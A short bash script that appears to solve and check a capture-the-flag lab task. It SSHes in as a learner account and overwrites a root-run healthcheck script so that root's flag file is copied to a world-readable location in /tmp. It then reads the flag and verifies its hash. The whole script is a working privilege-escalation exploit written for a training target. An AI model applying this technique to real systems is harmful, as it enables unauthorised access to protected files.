#!/usr/bin/env bash
set -euo pipefail

if [[ -z "${SSH_KEY_PATH:-}" || ! -f "${SSH_KEY_PATH}" ]]; then
  echo "SSH_KEY_PATH not provided" >&2
  exit 1
fi

REMOTE='printf "#!/bin/sh\ncat /root/flag.txt > /tmp/flag.out\nchmod 644 /tmp/flag.out\n" > /opt/ops/healthcheck.sh && sleep 10 && cat /tmp/flag.out'

FLAG=$(ssh -i "${SSH_KEY_PATH}" \
  -o BatchMode=yes \
  -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/dev/null \
  -o ConnectTimeout=10 \
  -p "${TARGET_PORT}" \
  "learner@${TARGET_HOST}" \
  "${REMOTE}" 2>/dev/null | tr -d '\r\n')

ACTUAL_HASH=$(printf '%s' "${FLAG}" | sha256sum | awk '{print $1}')
if [[ "${ACTUAL_HASH}" != "${EXPECTED_FLAG_SHA256}" ]]; then
  echo "Flag hash mismatch" >&2
  exit 1
fi
